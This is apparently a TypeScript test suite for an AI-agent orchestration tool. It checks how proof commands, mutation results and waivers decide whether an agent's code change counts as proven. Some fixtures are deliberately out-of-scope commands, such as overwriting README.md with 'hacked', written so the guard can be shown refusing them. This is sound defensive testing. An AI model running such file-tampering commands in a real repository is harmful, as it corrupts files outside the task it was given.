      orchestrator: req => planVia(req, [{ ...cand('T1', { edit_targets: ['package.json'], verify_cmd: VERIFY, produces_proofs: ['PR-1', 'PR-2'] }), task_mode: 'feature', test_seam: 'the module', spec_card: CARD } as never]),
      worker: req => done(req, { 'package.json': worker }),
    })
    const run = await runMission(repo, missionOf(anchorOf(['OC-1'], [{ id: 'PR-1', cmd: pr }, { id: 'PR-2', cmd: `cp package.json ${seen}` }]), { goal: PKG_GOAL }), transport)
    expect(run.result.status).toBe('FAILED')
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'ONE_WAY_DOOR_UNPROVEN', task: 'T1', label: 'non-js', form: 'modified', pr: 'PR-1', files: ['package.json'] })
    expect(readFileSync(seen, 'utf8')).toBe(worker)
    expect(gatefixes(transport)).toBe(0)
  })

  // P2.
  it('a PR-* that creates an edit target the worker left absent is refused and the file removed', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'test/pkg.test.js': fileTest('package.json', '1\\.1\\.0') })
    const seen = join(repo.root, '.swarm', 'seen-gen.txt')
    const transport = new ScriptedTransport({
      orchestrator: req => planVia(req, [{ ...cand('T1', { edit_targets: ['package.json', 'src/gen.js'], verify_cmd: VERIFY, produces_proofs: ['PR-1', 'PR-2'] }), task_mode: 'feature', test_seam: 'the module', spec_card: CARD } as never]),
      worker: req => done(req, { 'package.json': PKG.replace('1.0.0', '1.1.0') }),
    })
    const run = await runMission(repo, missionOf(anchorOf(['OC-1'], [{ id: 'PR-1', cmd: `${VERIFY} && echo "export const g = 1" > src/gen.js` }, { id: 'PR-2', cmd: `test -f src/gen.js && touch ${seen} || true` }]), { goal: PKG_GOAL }), transport)
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'ONE_WAY_DOOR_UNPROVEN', task: 'T1', label: 'non-js', form: 'modified', pr: 'PR-1', files: ['src/gen.js'] })
    expect(existsSync(seen)).toBe(false)
  })

  // P1.
  it('a PR-* that rewrites a tracked file outside the edit targets is refused and restored', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'README.md': '# shop\n', 'test/pkg.test.js': fileTest('package.json', '1\\.1\\.0') })
    const { run } = await one(repo, ['package.json'], { 'package.json': PKG.replace('1.0.0', '1.1.0') }, { pr: `${VERIFY} && echo hacked > README.md`, goal: PKG_GOAL })
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'ONE_WAY_DOOR_UNPROVEN', task: 'T1', label: 'non-js', form: 'modified', pr: 'PR-1', files: ['README.md'] })
  })

  // F19.
  it('a ~350-char verify_cmd does not lose the plan fault: still no gatefix', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'README.md': '# shop\n', 'test/pkg.test.js': fileTest('package.json', '1\\.1\\.0') })
    const verify = `${VERIFY} && echo ${'x'.repeat(340)}`
    const { run, transport } = await one(repo, ['package.json'], { 'package.json': PKG.replace('1.0.0', '1.1.0') }, { verify, pr: `${VERIFY} && echo hacked > README.md`, goal: PKG_GOAL })
    expect(run.result.status).toBe('FAILED')
    expect(run.result.reason).toMatch(/^ONE_WAY_DOOR_UNPROVEN: T1: /)
    expect(gatefixes(transport)).toBe(0)
  })

  // F18/P13.
  it('a sole PR-* writing untracked build output is DONE; the output is removed and noted', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/fee.js': FEE_BASE })
    const { run } = await one(repo, ['src/fee.js', 'test/fee.test.js'], { 'src/fee.js': FEE, 'test/fee.test.js': FEE_TEST }, { pr: `${VERIFY} && mkdir -p dist && cp src/fee.js dist/fee.js` })
    expect(run.result.status, run.result.reason).toBe('DONE')
    expect(doorDecisionOf(run)).toEqual({ task: 'T1', notes: expect.arrayContaining([{ kind: 'output-removed', pr: 'PR-1', files: ['dist/fee.js'] }]) })
    expect(existsSync(join(repo.root, 'dist/fee.js'))).toBe(false)
  })

  // F10.
  it('an agent-lint finding on a non-JS one-way task earns one gatefix pass, which repairs it', { timeout: SLOW }, async () => {
    const lint = JSON.stringify({ rules: [{ id: 'no-latest', forbid_regex: '"latest"', message: 'pin dependency versions' }] })
    const repo = repoWith({ 'package.json': PKG, 'verify/agent-lint.json': lint, 'test/pkg.test.js': fileTest('package.json', 'left-pad') })
    const transport = new ScriptedTransport({
      orchestrator: plan(['package.json']),
      worker: req => done(req, { 'package.json': PKG.replace('"version"', `"dependencies": { "left-pad": "${req.agentRunId.endsWith('-gatefix') ? '1.3.0' : 'latest'}" }, "version"`) }),
    })
    const run = await runMission(repo, mission(), transport)
    expect(gatefixes(transport)).toBe(1)
    expect(run.result.status, run.result.reason).toBe('DONE')
  })
})

// =============================================================================================
// Pure unit tests: one-way-proof.ts

const M = (killed: number, tested: number, timedOut = 0) => ({ killed, tested, timedOut })
const js = (path = 'src/a.js', sites = 3, mutants = M(3, 3)): OneWayFile => ({ path, cls: 'js', sites, mutants })
const nonjs = (path: string): OneWayFile => ({ path, cls: 'non-js', sites: 0, mutants: M(0, 0) })
const noAudit: OneWayAudit = { warnings: [], waivers: [] }
const proofsOf = (runs: OneWayProofs['runs'] = [], shared: string[] = []) => async (): Promise<OneWayProofs> => ({ runs, shared })
const pass = (cmd = 'node --test') => ({ id: 'PR-1', cmd, exitCode: 0, timedOut: false, modified: [], removed: [] })
const caught = async () => ({ detected: true, by: 'verify_cmd' })
const missed = async () => ({ detected: false, by: '' })
const judge = (over: Partial<Parameters<typeof judgeOneWayDoor>[0]>) =>
  judgeOneWayDoor({ files: [js()], waivers: [], models: [], verifyCmd: 'node --test', mode: 'feature', audit: noAudit, proofs: proofsOf([pass()]), lint: () => [], revert: caught, ...over })
const MM: OneWayWaiver = { gate: 'micro_mutation', reason: 'insufficient_mutable_operators' }
const audit = (over: Partial<OneWayAudit>): OneWayAudit => ({ ...noAudit, ...over })

// P0-3 r3.
describe('one-way-proof.ts: door detection, ratios, waivers and stop codes', () => {
  // F16/F22.
  it('JS = .js .mjs .cjs .ts .mts .cts .jsx .tsx; neutral = docs, tests dirs, verify/**, .swarm/**; everything else non-JS', () => {
    for (const path of ['a.js', 'a.mjs', 'a.cjs', 'a.ts', 'a.mts', 'a.cts', 'a.jsx', 'a.tsx']) expect([path, classifyOneWayPath(path)]).toEqual([path, 'js'])
    for (const path of ['a.vue', 'a.py', 'Makefile', 'a.html', 'a.tf', 'a.prisma', 'a.proto', 'a.xml', 'a.graphql', 'Dockerfile', 'a.sh', 'a.sql', 'ci.yml', 'package.json', 'a.css', 'types/a.d.ts']) expect([path, classifyOneWayPath(path)]).toEqual([path, 'non-js'])
    for (const path of ['README.md', 'docs/x.mdx', 'notes.txt', 'verify/ledger.tsv', '.swarm/x.json', 'LICENSE']) expect([path, classifyOneWayPath(path)]).toEqual([path, 'neutral'])
  })

  // F17.
  it('deletions and comment-only JS changes are neutral; a string change is not', () => {
    expect(classifyOneWayFile({ path: 'src/a.js', deleted: true, before: 'x', after: '', sites: 0 })).toBe('neutral')
    expect(classifyOneWayFile({ path: 'src/a.js', deleted: false, before: 'const a = 1\n', after: '// why\nconst a = 1 /* c */\n\n', sites: 0 })).toBe('neutral')
    expect(classifyOneWayFile({ path: 'src/a.js', deleted: false, before: "const u = 'https://staging'\n", after: "const u = 'https://prod'\n", sites: 0 })).toBe('js')
    expect(classifyOneWayFile({ path: 'src/a.py', deleted: false, before: 'a = 1\n', after: '# c\na = 1\n', sites: 0 })).toBe('non-js')
    expect(jsCodeOf("const u = 'a//b' // c\n/* x */ `t/*${1}*/`")).toBe("constu='a//b'`t/*${1}*/`")
  })

  // F21.
  it('mutantsHold needs >= 1 tested, every one detected, and >= 1 real kill', () => {
    expect([mutantsHold(M(0, 0)), mutantsHold(M(1, 1)), mutantsHold(M(2, 3, 1)), mutantsHold(M(2, 3)), mutantsHold(M(0, 3, 3))]).toEqual([false, true, true, false, false])
  })

  // F21.
  it('a JS file whose own mutants all timed out (0 real kills) is unproven', async () => {
    const verdict = await judge({ files: [js('src/a.js', 3, M(0, 3, 3))] })
    expect(verdict).toMatchObject({ ok: false, code: 'ONE_WAY_DOOR_UNPROVEN', planFault: false })
    expect(ratioOf(detailOf(verdict))).toEqual({ killed: 0, timedOut: 3, tested: 3 })
  })

  // F2.
  it('a timed-out mutant counts as detected next to a real kill; the ratio says so', async () => {
    expect((await judge({ files: [js('src/a.js', 3, M(2, 3, 1))] })).ok).toBe(true)
    expect(doorOf(oneWayMutantGuidance(M(1, 3, 1), ['src/c.js']))).toEqual({ label: 'js', form: 'ratio', killed: 1, timedOut: 1, tested: 3, crashed: 0, of: [], need: 'every-detected', pinning: 'src/c.js' })
  })

  // F15.
  it('each JS file needs its own proof: a fully killed sibling never vouches for a file with 0 own tested mutants', async () => {
    const verdict = await judge({ files: [js('src/a.js'), js('src/b.js', 2, M(0, 0))], revert: missed })
    expect(verdict).toMatchObject({ ok: false, code: 'ONE_WAY_DOOR_UNPROVEN' })
    expect(doorOf(detailOf(verdict))).toMatchObject({ label: 'js', form: 'untested', path: 'src/b.js', ext: '.js', sites: 2 })
  })

  // F15/F17.
  it('a JS file with no mutable changed line rests on its own revert mutant', async () => {
    const reverted: string[][] = []
    const revert = async (paths: readonly string[]) => {
      reverted.push([...paths])
      return { detected: paths[0] !== 'src/b.js', by: 'verify_cmd' }
    }
    expect((await judge({ files: [js('src/a.js'), js('src/c.js', 0, M(0, 0))], revert })).ok).toBe(true)
    expect(reverted).toEqual([['src/c.js']])
    const verdict = await judge({ files: [js('src/a.js'), js('src/b.js', 0, M(0, 0))], revert })
    expect(doorOf(detailOf(verdict))).toMatchObject({ form: 'restore', path: 'src/b.js', ext: '.js', sites: 0 })
    expect(await judge({ files: [js('src/b.js', 0, M(0, 0))], revert: missed, mode: 'refactor' })).toEqual({ ok: true, notes: ['behaviour-preserving refactor (unproven): src/b.js'] })
  })

  // F16.
  it('the non-JS files share one revert mutant (advisory when non-JS only); never a JS model demand', async () => {
    const reverted: string[][] = []
    const revert = async (paths: readonly string[]) => {
      reverted.push([...paths])
      return { detected: false, by: '' }
    }
    const verdict = await judge({ files: [nonjs('infra/a.tf'), nonjs('Makefile')], revert })
    expect(reverted).toEqual([['infra/a.tf', 'Makefile']])
    expect(verdict).toEqual({ ok: true, notes: ["advisory: restoring infra/a.tf, Makefile to base leaves verify_cmd and the task's PR-* passing; a check (test or PR-*) that fails when infra/a.tf, Makefile are restored to base would pin it"] })
    expect(await judge({ files: [nonjs('infra/a.tf')], revert: caught })).toEqual({ ok: true, notes: [] })
    expect(await judge({ files: [], revert: missed })).toEqual({ ok: true, notes: ['neutral-only: no file needs a proof'] })
  })

  // F13 (D7/D11).
  it('a bounded model row proves only with an all-killed tally; an exhaustive one always', async () => {
    const row = (tier: string, mutants?: { killed: number; tested: number }): OneWayModel => ({ id: 'm', tier, mutants, files: ['src/a.js'] })
    expect(modelProves(row('exhaustive'))).toBe(true)
    expect(modelProves(row('bounded'))).toBe(false)
    expect(modelProves(row('bounded', { killed: 1, tested: 2 }))).toBe(false)
    expect(modelProves(row('bounded', { killed: 2, tested: 2 }))).toBe(true)
    expect(modelProves(row('unverified'))).toBe(false)
    expect((await judge({ files: [js('src/a.js', 2, M(0, 0))], models: [row('exhaustive')] })).ok).toBe(true)
  })

  // D11.
  it('only a passing block / seam ledger row pinning a changed file is a one-way model', () => {
    const r = (kind: string, status: string, pinned = ['src/a.js']) => ({ property_id: `${kind}-${status}`, kind, status, tier: 'exhaustive', mutants: '3/3/9', pinned })
    const rows = [r('block', 'pass'), r('seam', 'pass'), r('block', 'fail'), r('block', 'stale'), r('seam', 'never_run'), r('property', 'pass'), r('block', 'pass', ['src/z.js'])]
    expect(oneWayModelRows(rows, ['src/a.js']).map(model => model.id)).toEqual(['block-pass', 'seam-pass'])
    expect(oneWayModelRows([r('block', 'pass', ['src/a.js', 'src/q.js'])], ['src/a.js'])[0]).toEqual({ id: 'block-pass', tier: 'exhaustive', mutants: { killed: 3, tested: 3 }, files: ['src/a.js'] })
  })

  // F8/P3/P4.
  it('the per-file proof replaces micro_mutation, wiring, vacuous_test and layout_or_copy waivers; others count as a plan fault', async () => {
    const replaced: OneWayWaiver[] = [MM, { gate: 'micro_mutation', reason: 'wiring_task' }, { gate: 'wiring', reason: 'wiring_task' }, { gate: 'vacuous_test', reason: 'wiring_task' }, { gate: 'layout_or_copy', reason: 'layout_or_copy_target', excused_files: ['src/a.css'] }, { gate: 'layout_or_copy', reason: 'layout_or_copy_target' }]
    expect(countedOneWayWaivers(replaced)).toEqual([])
    const red = { gate: 'red_on_base', reason: 'constraint_waiver' }
    expect(countedOneWayWaivers([...replaced, red])).toEqual([red])
    const verdict = await judge({ waivers: [MM, red] })
    expect(verdict).toMatchObject({ ok: false, code: 'ONE_WAY_DOOR_WAIVER_REFUSED', planFault: true })
    expect(verdict.ok === false && verdict.detail).toContain('red_on_base (constraint_waiver)')
  })

  // P5/F20.
  it('a cswarm-waive line refuses a mixed JS + workflow door, is repairable, and says when it predates the task', async () => {
    const files = [js(), nonjs('.github/workflows/r.yml')]
    const added = await judge({ files, audit: audit({ waivers: [{ rule: 'DEVOPS-05', file: '.github/workflows/r.yml', line: 12, preexisting: false }] }) })
    expect(added).toMatchObject({ ok: false, code: 'ONE_WAY_DOOR_WAIVER_REFUSED', planFault: false })
    expect(added.ok === false && added.detail).not.toContain('predates')
    const old = await judge({ files, audit: audit({ waivers: [{ rule: 'DEVOPS-05', file: '.github/workflows/r.yml', line: 12, preexisting: true }] }) })
    expect(doorOf(detailOf(old))).toEqual({ form: 'waived', gates: [{ gate: 'workflow_audit', rule: 'DEVOPS-05', file: '.github/workflows/r.yml', line: 12, predates: true }], fix: 'remove-comment' })
  })

  // P6.
  it('strict audit warnings refuse a mixed JS + workflow door', async () => {
    const verdict = await judge({ files: [js(), nonjs('.github/workflows/r.yml')], audit: audit({ warnings: [{ rule: 'DEVOPS-07', file: '.github/workflows/r.yml', line: 9 }] }) })
    expect(verdict).toMatchObject({ ok: false, code: 'ONE_WAY_DOOR_UNPROVEN', planFault: false })
  })

  // F13 (D6)/P12.
  it('a failing or timed-out sole PR-* is unproven and repairable, naming it', async () => {
    expect(await judge({ proofs: proofsOf([{ ...pass(), exitCode: 1 }]) })).toMatchObject({ ok: false, code: 'ONE_WAY_DOOR_UNPROVEN', planFault: false })
    const hung = await judge({ proofs: proofsOf([{ ...pass(), exitCode: 0, timedOut: true }]) })
    expect(doorOf(detailOf(hung))).toMatchObject({ form: 'pr-failed', runs: [{ pr: 'PR-1', cmd: 'node --test', exit: 'timed-out' }] })
  })

  // F3.
  it('shared PR-* are named as left to the wave gate', async () => {
    const verdict = await judge({ proofs: proofsOf([{ ...pass('npm test'), exitCode: 2 }], ['PR-2']) })
    expect(doorOf(detailOf(verdict))).toEqual({ label: 'js', form: 'pr-failed', runs: [{ pr: 'PR-1', cmd: 'npm test', exit: 2 }], shared: ['PR-2'] })
  })

  // F9/F19.
  it('a PR-* that modified a tracked file is a plan fault (a field, not a marker); untracked output is only noted', async () => {
    const verdict = await judge({ proofs: proofsOf([{ ...pass(), modified: ['package.json'] }]) })
    expect(verdict).toMatchObject({ ok: false, code: 'ONE_WAY_DOOR_UNPROVEN', planFault: true })
    expect(doorOf(detailOf(verdict))).toEqual({ label: 'js', form: 'modified', pr: 'PR-1', files: ['package.json'] })
    expect(await judge({ proofs: proofsOf([{ ...pass(), removed: ['dist/a.js', 'dist/b.js'] }]) })).toEqual({ ok: true, notes: ['PR-1 output removed: dist/a.js, dist/b.js'] })
  })

  // F10/F20.
  it('the one-way stop codes are gate-repair codes (plan faults are filtered by their field)', () => {
    expect(GATE_REPAIR_CODES.has('ONE_WAY_DOOR_UNPROVEN')).toBe(true)
    expect(GATE_REPAIR_CODES.has('ONE_WAY_DOOR_WAIVER_REFUSED')).toBe(true)
  })

  // F16.
  it('the Makefile label keeps its name', async () => {
    const verdict = await judge({ files: [nonjs('Makefile')], lint: () => [{ code: 'LINT_X', file: 'Makefile', line: 2 }] })
    expect(doorOf(detailOf(verdict))).toEqual({ label: 'non-js', form: 'lint', count: 1, where: ['LINT_X Makefile:2'] })
  })

  // F11.
  it('the ratio leads a mutant refusal and survives a 400-char cap with a deep path', async () => {
    const deep = `src/${'very-deep-directory/'.repeat(12)}pay.js`
    const verdict = await judge({ files: [js(deep, 2, M(1, 2))] })
    expect(ratioOf(detailOf(verdict)?.slice(0, 120))).toEqual({ killed: 1, timedOut: 0, tested: 2 })
  })
})

// =============================================================================================
// P0-3 r3b: a one-way door with NON-JS targets gets its check at plan time (the gatefix can only
// strengthen a test that is an edit target; it can never add one or write a PR-*).

// P0-3 r3b (FIX-FINAL).
describe('non-JS-only one-way doors plan and pass on the four gates; mixed tasks need a check', () => {
  const PR = `${VERIFY} && grep -q done src/other.txt`
  // PR-1 is shared with T2, so T1 owns no PR-*.
  const tasks = (targets: string[], verify = VERIFY) => [
    { ...cand('T1', { edit_targets: targets, verify_cmd: verify, produces_proofs: ['PR-1'] }), task_mode: 'feature', test_seam: 'the module', spec_card: CARD } as never,
    { ...cand('T2', { edit_targets: ['src/other.txt'], verify_cmd: 'grep -q done src/other.txt', produces_proofs: ['PR-1'] }), spec_card: { ...CARD, door_type: 'two_way' } } as never,
  ]
  const BUMP = PKG.replace('1.0.0', '1.1.0')
  const IGNORES = nodeTest([], ['assert.equal(1, 1)'])
  const READS = fileTest('package.json', '1\\.1\\.0')
  const shared = (worker: (req: AgentTransportRequest) => Files, orchestrator = (req: AgentTransportRequest) => planVia(req, tasks(['package.json', 'test/pkg.test.js']))) =>
    new ScriptedTransport({ orchestrator, worker: req => ((req.task as TaskPacket).task_id === 'T1' ? done(req, worker(req)) : doneWorker(req)) })
  const repoOf = () => repoWith({ 'package.json': PKG, 'src/other.txt': 'todo\n', 'src/pkg.js': 'export const v = 1\n' })

  // FIX-FINAL.
  it('a package.json-only one_way task with no test target and no owned PR-* plans with no refusal and is DONE', { timeout: SLOW }, async () => {
    const refused: string[] = []
    const orchestrator = async (req: AgentTransportRequest) => {
      try {
        return await planVia(req, tasks(['package.json'], 'grep -q 1.1.0 package.json'))
      } catch (error) {
        refused.push(JSON.stringify((error as { details?: unknown }).details ?? String(error)))
      }
      return planVia(req, tasks(['package.json', 'test/pkg.test.js']))
    }
    const run = await runMission(repoOf(), mission(PR), shared(() => ({ 'package.json': BUMP }), orchestrator))
    expect(refused).toEqual([])
    expect(run.result.status, run.result.reason).toBe('DONE')
  })

  // FIX-FINAL.
  it('a mixed JS + package.json one_way task with a grep verify, no test target and no owned PR-* is refused at plan time with the exact fix', { timeout: 30_000 }, async () => {
    const repo = repoOf()
    const transport = new ScriptedTransport({ orchestrator: req => planVia(req, tasks(['package.json', 'src/pkg.js'], 'grep -q 1.1.0 package.json')), worker: req => doneWorker(req) })
    const run = await runMission(repo, mission(PR), transport)
    expect(run.result.status).not.toBe('DONE')
    expect(needsCheckOf(run.result.reason)).toEqual({ task: 'T1', js: ['src/pkg.js'], exampleTest: 'test/pkg.test.js', runner: 'node --test', fix: ['edit_targets', 'verify_cmd', 'produces_proofs'] })
  })

  // P0-3 r3b.
  it('package.json one_way task with a test target that reads package.json is DONE', { timeout: SLOW }, async () => {
    const transport = shared(() => ({ 'package.json': BUMP, 'test/pkg.test.js': READS }))
    const run = await runMission(repoOf(), mission(PR), transport)
    expect(run.result.status, run.result.reason).toBe('DONE')
    expect(gatefixes(transport)).toBe(0)
  })

  // FIX-FINAL.
  it('a test target that ignores package.json is DONE with no gatefix; the advisory names the test to strengthen', { timeout: SLOW }, async () => {
    const transport = shared(() => ({ 'package.json': BUMP, 'test/pkg.test.js': IGNORES }))
    const run = await runMission(repoOf(), mission(PR), transport)
    expect(gatefixes(transport)).toBe(0)
    expect(run.result.status, run.result.reason).toBe('DONE')
    expect(doorDecisionOf(run)).toEqual({ task: 'T1', notes: [{ kind: 'advisory', files: ['package.json'], test: 'test/pkg.test.js' }] })
  })

  // FIX-FINAL.
  it('the orchestrator\'s submit_plan description states the plan-time rule in one sentence', () => {
    const tool = buildSessionTools({ request: { role: 'opus_orchestrator' } } as never).find(item => item.name === 'submit_plan')
    // prose-pin-ok: the planner-facing tool description is a documented one-sentence rule; its wording is the contract
    expect(tool?.description).toContain('A one_way task editing JS and non-JS files needs a test file in its edit_targets, a test-runner verify_cmd or a PR-* only it produces.')
  })

  // FIX-FINAL-3 (F7).
  it('the non-JS revert is advisory alone and beside JS; both name the test edit target', async () => {
    const files = [nonjs('package.json'), nonjs('deploy/app.yml')]
    const named = await judge({ files, revert: missed, tests: ['test/pkg.test.js', 'test/app.test.js'] })
    expect(named).toEqual({ ok: true, notes: ["advisory: restoring package.json, deploy/app.yml to base leaves verify_cmd and the task's PR-* passing; test/pkg.test.js (an edit target) failing when package.json, deploy/app.yml are restored to base would pin it"] })
    const mixed = await judge({ files: [js(), ...files], revert: missed, tests: ['test/pkg.test.js'] })
    expect(mixed).toEqual({ ok: true, notes: ["advisory: restoring package.json, deploy/app.yml to base leaves verify_cmd and the task's PR-* passing; test/pkg.test.js (an edit target) failing when package.json, deploy/app.yml are restored to base would pin it"] })
    const bare = await judge({ files: [js(), ...files], revert: missed })
    expect(bare).toEqual({ ok: true, notes: ["advisory: restoring package.json, deploy/app.yml to base leaves verify_cmd and the task's PR-* passing; a check (test or PR-*) that fails when package.json, deploy/app.yml are restored to base would pin it"] })
    expect(await judge({ files: [js(), ...files], revert: caught, tests: ['test/pkg.test.js'] })).toEqual({ ok: true, notes: [] })
  })
})

// =============================================================================================
// P0-3 r3 judge round 3: F24 (unsampled JS files fall back to their revert mutant), F28 (>= 1 real
// kill task-wide), F25 (fail-closed comment-only check) and the surviving plants J6, J8, J9, J10, J14.

// P0-3 r3 (F24, F25, F28, J6, J8, J14).
describe('one-way-proof.ts: unsampled files, comment detection and revert checks', () => {
  // F24.
  it('a JS file with sites but 0 sampled mutants rests on its revert mutant, not a refusal', async () => {
    const reverted: string[][] = []
    const revert = async (paths: readonly string[]) => {
      reverted.push([...paths])
      return { detected: true, by: 'verify_cmd' }
    }
    expect(await judge({ files: [js('src/a.js'), js('src/b.js', 2, M(0, 0))], revert, testRunner: true })).toEqual({ ok: true, notes: [] })
    expect(reverted).toEqual([['src/b.js']])
  })

  // F24.
  it('an unsampled JS file whose revert survives is unproven; with a test runner it says "not sampled", never "make verify_cmd a test runner"', async () => {
    const sampled = await judge({ files: [js('src/a.js'), js('src/b.js', 2, M(0, 0))], revert: missed, testRunner: true })
    expect(sampled).toMatchObject({ ok: false, code: 'ONE_WAY_DOOR_UNPROVEN', planFault: false })
    const detail = sampled.ok ? '' : sampled.detail
    expect(doorOf(detail)).toEqual({ label: 'js', form: 'restore', path: 'src/b.js', ext: '.js', sites: 2, caughtBy: null, advice: 'add-test-or-model', dead: 0 })
    expect(detail).not.toMatch(/make verify_cmd/)
    const bare = await judge({ files: [js('src/b.js', 2, M(0, 0))], revert: missed, testRunner: false })
    expect(doorOf(detailOf(bare))).toEqual({ label: 'js', form: 'untested', path: 'src/b.js', ext: '.js', sites: 2, advice: 'make-test-runner' })
    // An unsampled file with sites never gets the refactor pass.
    expect((await judge({ files: [js('src/b.js', 2, M(0, 0))], revert: missed, mode: 'refactor' })).ok).toBe(false)
  })

  // F30.
  it('an unsampled file with sites rests on its revert only when the mutation gate ran (>= 1 real kill task-wide) and the verify_cmd is a test runner', async () => {
    const revert = async () => ({ detected: true, by: 'verify_cmd' })
    // The gate never ran / tested 0 mutants: every file has 0 tested, 0 kills anywhere.
    // INTEG-2 F34: "make verify_cmd a test runner" only when it is not one.
    for (const testRunner of [true, false]) {
      const never = await judge({ files: [js('src/fee.js', 3, M(0, 0))], revert, testRunner })
      expect(never).toMatchObject({ ok: false, code: 'ONE_WAY_DOOR_UNPROVEN', planFault: false })
      expect(doorOf(detailOf(never))).toEqual({ label: 'js', form: 'untested', path: 'src/fee.js', ext: '.js', sites: 3, advice: testRunner ? 'faster-test' : 'make-test-runner' })
    }
    // Real kills elsewhere but verify_cmd is no test runner: still unproven.
    expect((await judge({ files: [js('src/a.js'), js('src/b.js', 2, M(0, 0))], revert, testRunner: false })).ok).toBe(false)
    // A no-site file keeps the revert path without the gate (as at 88f4b21).
    expect(await judge({ files: [js('src/c.js', 0, M(0, 0))], revert, testRunner: false })).toEqual({ ok: true, notes: [] })
  })

  // F31.
  it('the unsampled file\'s revert must be detected by verify_cmd (the check that made the real kill), never only by a PR-*', async () => {
    const byPr = async () => ({ detected: true, by: 'PR-1' })
    expect((await judge({ files: [js('src/a.js'), js('src/b.js', 2, M(0, 0))], revert: byPr, testRunner: true })).ok).toBe(false)
    expect((await judge({ files: [js('src/a.js'), js('src/b.js', 2, M(0, 0))], revert: caught, testRunner: true })).ok).toBe(true)
  })

  // F32.
  it('a trailing comment on a logic line never makes the logic change neutral (the line has sites)', () => {
    expect(classifyOneWayFile({ path: 'src/d.js', deleted: false, before: 'const x = a > b\n', after: 'const x = a > b // cmp\n', sites: 1 })).toBe('js')
    expect(classifyOneWayFile({ path: 'src/d.js', deleted: false, before: 'const x = a / 2\n', after: '// half\nconst x = a / 2\n', sites: 0 })).toBe('neutral')
  })

  // F33.
  it('a .jsx/.tsx file is comment-only only when its raw non-comment lines are equal (an apostrophe in JSX text cannot hide a string change)', () => {
    const before = "export const A = () => <p>don't</p>\nexport const U = 'https://staging.example'\n"
    const after = "export const A = () => <p>don't</p>\nexport const U = 'https://prod.example'\n"
    expect(classifyOneWayFile({ path: 'src/v.jsx', deleted: false, before, after, sites: 0 })).toBe('js')
    expect(classifyOneWayFile({ path: 'src/v.tsx', deleted: false, before: 'const a = 1\n', after: '// c\n/* d */\nconst a = 1\n', sites: 0 })).toBe('neutral')
  })

  // F28.
  it('timeouts count as detected and the >= 1 real kill is task-wide, not per file', async () => {
    // The budget run: s1 killed, s5's only sampled mutant timed out, s6 never sampled (revert).
    expect(await judge({ files: [js('src/s1.js', 1, M(1, 1)), js('src/s5.js', 1, M(0, 1, 1)), js('src/s6.js', 1, M(0, 0))], testRunner: true })).toEqual({ ok: true, notes: [] })
    const none = await judge({ files: [js('src/a.js', 2, M(0, 2, 2)), js('src/b.js', 1, M(0, 1, 1))] })
    expect(none).toMatchObject({ ok: false, code: 'ONE_WAY_DOOR_UNPROVEN' })
    expect(doorOf(detailOf(none))).toEqual({ label: 'js', form: 'ratio', killed: 0, timedOut: 3, tested: 3, crashed: 0, of: ['src/a.js', 'src/b.js'], need: 'real-kill', pinning: null })
  })

  // F25.
  it('a `//` inside a regex literal never hides a logic change (fail closed: neutral needs equal code AND 0 sites)', () => {
    const before = 'export const ok = (s, n) => /^https:\\/\\//.test(s) && n > 100\n'
    const after = 'export const ok = (s, n) => /^https:\\/\\//.test(s) && n > 100 || n > 0\n'
    expect(jsCodeOf(before)).not.toBe(jsCodeOf(after))
    expect(classifyOneWayFile({ path: 'src/redir.js', deleted: false, before, after, sites: 0 })).toBe('js')
    expect(jsCodeOf('const r = a / b // why\n')).toBe('constr=a/ b // why')
    expect(classifyOneWayFile({ path: 'src/a.js', deleted: false, before: 'const a = 1\n', after: '// why\nconst a = 1\n', sites: 1 })).toBe('js')
  })

  // J6.
  it('JS files with no mutable changed line are reverted one by one, never together', async () => {
    const reverted: string[][] = []
    const revert = async (paths: readonly string[]) => {
      reverted.push([...paths])
      return { detected: paths.includes('src/c.js'), by: 'verify_cmd' }
    }
    const verdict = await judge({ files: [js('src/b.js', 0, M(0, 0)), js('src/c.js', 0, M(0, 0))], revert })
    expect(reverted).toEqual([['src/b.js']])
    expect(doorOf(detailOf(verdict))).toMatchObject({ form: 'restore', path: 'src/b.js', ext: '.js', sites: 0 })
    reverted.length = 0
    expect((await judge({ files: [js('src/c.js', 0, M(0, 0)), js('src/d.js', 0, M(0, 0))], revert })).ok).toBe(false)
    expect(reverted).toEqual([['src/c.js'], ['src/d.js']])
  })

  // J8.
  it('a revert check that timed out does not count as detected', () => {
    expect([revertCaught({ exitCode: 1, timedOut: false }), revertCaught({ exitCode: 124, timedOut: true }), revertCaught({ exitCode: 0, timedOut: false })]).toEqual([true, false, false])
  })

  // J14.
  it('only refactor mode accepts a no-site JS file whose revert survives; feature, bugfix and wiring are unproven', async () => {
    for (const mode of ['feature', 'bugfix', 'wiring']) {
      expect([mode, (await judge({ files: [js('src/b.js', 0, M(0, 0))], revert: missed, mode })).ok]).toEqual([mode, false])
    }
    expect((await judge({ files: [js('src/b.js', 0, M(0, 0))], revert: missed, mode: 'refactor' })).ok).toBe(true)
  })
})

// P0-3 r3 (F24, F25, J8, J9, J10, J14).
describe('engine repros: unsampled files, budget exhaustion and PR-* reverts', () => {
  const gtFile = (i: number) => `export const f${i} = n => n > ${i}\n`
  const gtTest = (count: number) => nodeTest(Array.from({ length: count }, (_, i) => `import { f${i} } from '../src/m${i}.js'`), Array.from({ length: count }, (_, i) => `assert.deepEqual([f${i}(${i}), f${i}(${i + 1})], [false, true])`))
  const manyFiles = (count: number) => {
    const files: Files = { 'test/m.test.js': gtTest(count) }
    for (let i = 0; i < count; i++) files[`src/m${i}.js`] = gtFile(i)
    return files
  }

  for (const count of [13, 14]) {
    // F24.
    it(`${count} JS files, each one boundary site, one test killing all: DONE (the unsampled file rests on its revert mutant)`, { timeout: SLOW * 4 }, async () => {
      const files = manyFiles(count)
      const { run, transport } = await one(repoWith({ 'package.json': PKG }), Object.keys(files), files)
      expect(run.result.status, run.result.reason).toBe('DONE')
      expect(microOf(run)).toMatchObject({ killed: 12, tested: 12, sampled: 12, sites: count })
      expect(gatefixes(transport)).toBe(0)
    })
  }

  // A ~600 ms suite and a 2 s budget: the first mutant is a real kill, then the budget runs out.
